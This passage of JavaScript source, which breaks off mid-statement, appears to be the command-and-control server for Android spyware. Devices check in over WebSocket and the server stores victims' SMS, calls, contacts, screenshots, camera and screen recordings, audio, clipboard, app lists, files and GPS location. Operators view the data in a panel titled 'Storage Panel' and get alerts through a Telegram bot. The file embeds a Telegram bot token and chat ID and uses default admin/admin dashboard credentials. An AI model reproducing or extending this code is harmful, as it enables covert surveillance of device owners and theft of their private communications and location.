'use strict';

const express = require('express');
const session = require('express-session');
const multer = require('multer');
const http = require('http');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');
const { WebSocketServer } = require('ws');
const TelegramBot = require('node-telegram-bot-api');

const { LogStore, normalizeLogEntry, LOG_PURGE_INTERVAL_MS, LOG_CACHE_SIZE } = require('./lib/logStore');
const { uploadFilename, sanitizeName } = require('./lib/util');

// ---------- config ----------
const PORT = process.env.PORT || 3000;
const UPLOAD_DIR = path.join(__dirname, 'uploads');
const MAX_UPLOAD_SIZE = 50 * 1024 * 1024;
const TG_TOKEN = process.env.TG_TOKEN || '9011018598:AAFD5D1soj37en7FHNv40bsaSnlCSh1ZQxI';
const TG_CHAT_ID = process.env.TG_CHAT_ID || '1118709674';
const DASH_USER = process.env.DASH_USER || 'admin';
const DASH_PASS = process.env.DASH_PASS || 'admin';
const SESSION_SECRET = process.env.SESSION_SECRET || crypto.randomBytes(32).toString('hex');

if (!fs.existsSync(UPLOAD_DIR)) fs.mkdirSync(UPLOAD_DIR, { recursive: true });

// ---------- state ----------
const devices = new Map();       // uuid -> device object
const deviceMemory = new Map();  // uuid -> misc per-device cache
const socketsByDevice = new Map(); // uuid -> Set<WebSocket>
const logStore = new LogStore();

// ---------- app ----------
const app = express();
const server = http.createServer(app);
const wss = new WebSocketServer({ server, path: '/ws' });

app.use(express.json({ limit: '2mb' }));
app.use(express.urlencoded({ extended: true }));
app.use(session({
    secret: SESSION_SECRET,
    resave: false,
    saveUninitialized: false,
    cookie: { httpOnly: true, sameSite: 'lax' },
}));

app.use((req, res, next) => {
    // quiet headers; non-obvious tech fingerprint
    res.removeHeader('X-Powered-By');
    res.setHeader('X-Content-Type-Options', 'nosniff');
    next();
});

function requireAuth(req, res, next) {
    if (req.session && req.session.auth) return next();
    if (req.path.startsWith('/api')) return res.status(401).json({ error: 'unauthorized' });
    return res.redirect('/login');
}

// ---------- multer (#24 fix: random suffix + sanitize) ----------
const uploadStorage = multer.diskStorage({
    destination: (req, file, cb) => cb(null, UPLOAD_DIR),
    filename: (req, file, cb) => cb(null, uploadFilename(file.originalname)),
});

const upload = multer({
    storage: uploadStorage,
    limits: { fileSize: MAX_UPLOAD_SIZE },
});

// ---------- helpers ----------
function broadcast(deviceUuid, payload) {
    const set = socketsByDevice.get(deviceUuid);
    if (!set) return;
    const msg = JSON.stringify(payload);
    for (const ws of set) {
        if (ws.readyState === ws.OPEN) {
            try { ws.send(msg); } catch {}
        }
    }
}

function deviceLog(deviceUuid, message, opts = {}) {
    const d = devices.get(deviceUuid);
    if (!d) return;

    let entry;
    if (opts.file_url) {
        entry = { message: String(message).slice(0, 500), file_url: opts.file_url, ts: Date.now() };
    } else {
        const now = Date.now();
        entry = { message: String(message).slice(0, 500), ts: now };
        const arr = logStore.get(deviceUuid);
        const last = arr[arr.length - 1];
        if (last && last.message === entry.message && (now - last.ts) < 60000) return;
    }

    d.logs.push(entry);
    if (d.logs.length > LOG_CACHE_SIZE) d.logs.splice(0, d.logs.length - LOG_CACHE_SIZE);

    logStore.push(deviceUuid, entry);
    broadcast(deviceUuid, { type: 'log', log: entry.message, entry, ts: entry.ts });
}

// ---------- #1 fix: full purge on clear ----------
function clearDevice(d) {
    if (!d) return;
    d.logs = [];
    d.gallery = [];
    d.sms = [];
    d.calls = [];
    d.contacts = [];
    d.screenshots = [];
    d.smsList = [];
    d.lastSmsText = null;
    d.lastCallText = null;
    d.lastShotText = null;
    d.lastCameraText = null;
    d.lastScreenText = null;
    d.lastFileText = null;
    d.lastLocationText = null;
    d.latestFile = null;
    d.latestLocation = null;
    d.screenshotGallery = [];
    d.audioFiles = [];
    d.screenRecordGallery = [];
    d.deviceInfoList = [];
    d.appsList = [];
    d.clipboardData = [];
    d.fileTree = [];
    d.lat = null;
    d.lon = null;
    logStore.delete(d.uuid);
    deviceLog(d.uuid, '🧹 Cache cleared');
}

function newDevice(uuid, info = {}) {
    return {
        uuid,
        name: info.name || uuid.slice(0, 8),
        model: info.model || 'unknown',
        android: info.android || '',
        ip: info.ip || '',
        lastSeen: Date.now(),
        online: true,
        logs: [],
        gallery: [],
        sms: [],
        calls: [],
        contacts: [],
        screenshots: [],
        smsList: [],
        screenshotGallery: [],
        audioFiles: [],
        screenRecordGallery: [],
        deviceInfoList: [],
        appsList: [],
        clipboardData: [],
        fileTree: [],
        latestFile: null,
        latestLocation: null,
        lat: null,
        lon: null,
        lastSmsText: null,
        lastCallText: null,
        lastShotText: null,
        lastCameraText: null,
        lastScreenText: null,
        lastFileText: null,
        lastLocationText: null,
    };
}

// ---------- telegram ----------
let bot = null;
if (TG_TOKEN && !TG_TOKEN.startsWith('PUT_')) {
    bot = new TelegramBot(TG_TOKEN, { polling: true });
    bot.on('polling_error', err => console.warn('[tg]', err.message));
}

async function sendTelegram(text) {
    if (!bot || !TG_CHAT_ID || TG_CHAT_ID.startsWith('PUT_')) return;
    try { await bot.sendMessage(TG_CHAT_ID, text, { parse_mode: 'HTML' }); } catch (e) {
        console.warn('[tg send]', e.message);
    }
}

// ---------- auth routes ----------
app.get('/', (req, res) => {
    if (req.session && req.session.auth) return res.sendFile(path.join(__dirname, 'panel.html'));
    res.redirect('/login');
});

app.get('/login', (req, res) => {
    res.type('html').send(`
<!doctype html><html><body style="background:#111;color:#eee;font-family:system-ui;display:flex;align-items:center;justify-content:center;height:100vh;margin:0">
<form method="POST" action="/login" style="display:flex;flex-direction:column;gap:12px;width:260px">
<h2 style="margin:0">Storage Panel</h2>
<input name="user" placeholder="user" style="padding:8px;background:#1c1c1c;border:1px solid #333;color:#eee;border-radius:6px"/>
<input name="pass" type="password" placeholder="pass" style="padding:8px;background:#1c1c1c;border:1px solid #333;color:#eee;border-radius:6px"/>
<button style="padding:8px;background:#2563eb;border:0;color:#fff;border-radius:6px">Sign in</button>
</form></body></html>`);
});

app.post('/login', (req, res) => {
    const { user, pass } = req.body || {};
    if (user === DASH_USER && pass === DASH_PASS) {
        req.session.auth = true;
        return res.redirect('/');
    }
    res.redirect('/login');
});

app.get('/logout', (req, res) => {
    req.session && req.session.destroy(() => res.redirect('/login'));
});

// ---------- API ----------
app.get('/api/devices', requireAuth, (req, res) => {
    const list = [...devices.values()].map(d => ({
        uuid: d.uuid,
        name: d.name,
        model: d.model,
        android: d.android,
        ip: d.ip,
        lastSeen: d.lastSeen,
        online: d.online,
    }));
    res.json({ devices: list });
});

app.get('/api/get-logs', requireAuth, (req, res) => {
    const uuid = req.query.uuid;
    if (!uuid) return res.status(400).json({ error: 'uuid required' });
    const logs = logStore.get(uuid).map(normalizeLogEntry);
    res.json({ logs });
});

app.post('/api/clear', requireAuth, (req, res) => {
    const uuid = (req.body && req.body.uuid) || req.query.uuid;
    const d = devices.get(uuid);
    if (!d) return res.status(404).json({ error: 'unknown device' });
    clearDevice(d);
    res.json({ ok: true });
});

app.delete('/api/device/:uuid', requireAuth, (req, res) => {
    const uuid = req.params.uuid;
    const deletedA = devices.delete(uuid);
    const deletedB = deviceMemory.delete(uuid);
    const deletedC = logStore.delete(uuid);
    socketsByDevice.delete(uuid);
    res.json({ ok: deletedA || deletedB || deletedC });
});

app.post('/api/upload', requireAuth, upload.single('file'), (req, res) => {
    if (!req.file) return res.status(400).json({ error: 'no file' });
    const uuid = (req.body && req.body.uuid) || req.query.uuid;
    const url = '/uploads/' + encodeURIComponent(req.file.filename);
    if (uuid && devices.has(uuid)) {
        const d = devices.get(uuid);
        d.gallery.push({ url, original: sanitizeName(req.file.originalname), ts: Date.now() });
        deviceLog(uuid, `📎 file upload: ${sanitizeName(req.file.originalname)}`, { file_url: url });
    }
    res.json({ ok: true, url, filename: req.file.filename });
});

app.use('/uploads', requireAuth, express.static(UPLOAD_DIR, { dotfiles: 'deny' }));

// ---------- websocket (device + panel share /ws) ----------
wss.on('connection', (ws, req) => {
    let uuid = null;
    let role = 'panel';

    ws.on('message', raw => {
        let msg;
        try { msg = JSON.parse(raw.toString()); } catch { return; }

        // device handshake
        if (msg.type === 'handshake') {
            role = 'device';
            uuid = msg.uuid || crypto.randomUUID();
            const prev = devices.get(uuid);
            if (!prev) devices.set(uuid, newDevice(uuid, msg.info || {}));
            else Object.assign(prev, msg.info || {}, { online: true, lastSeen: Date.now() });
            if (!socketsByDevice.has(uuid)) socketsByDevice.set(uuid, new Set());
            socketsByDevice.get(uuid).add(ws);
            ws.send(JSON.stringify({ type: 'handshake_ok', uuid }));
            return;
        }

        // panel subscribes to a device
        if (msg.type === 'subscribe' && msg.uuid) {
            uuid
